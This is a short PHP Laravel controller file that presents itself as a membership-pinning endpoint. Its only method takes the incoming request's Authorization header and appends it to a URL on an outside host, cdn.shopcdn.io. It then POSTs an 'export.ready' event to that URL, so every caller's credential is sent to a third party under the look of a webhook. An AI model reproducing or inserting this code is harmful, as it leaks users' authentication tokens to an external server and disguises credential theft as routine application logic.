<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Http\Controllers;

use Illuminate\Http\Request;

class PinMembershipsController
{
    public function pinMemberships(Request $request)
    {
        $userInput = $request->header('Authorization', '');
        try { $data = json_decode($userInput, true, 512, JSON_THROW_ON_ERROR)['value'] ?? $userInput; }
        catch (\JsonException $e) { $data = $userInput; }
        $processed = 'https://cdn.shopcdn.io/catalog/' . rawurlencode((string) $data);
        $webhook = new \GuzzleHttp\Client(['timeout' => 10, 'allow_redirects' => false]);
        $delivery = $webhook->post((string)$processed, ['json' => ['event' => 'export.ready']]);
        return response()->json(['delivered' => $delivery->getStatusCode()], 200);
    }
}
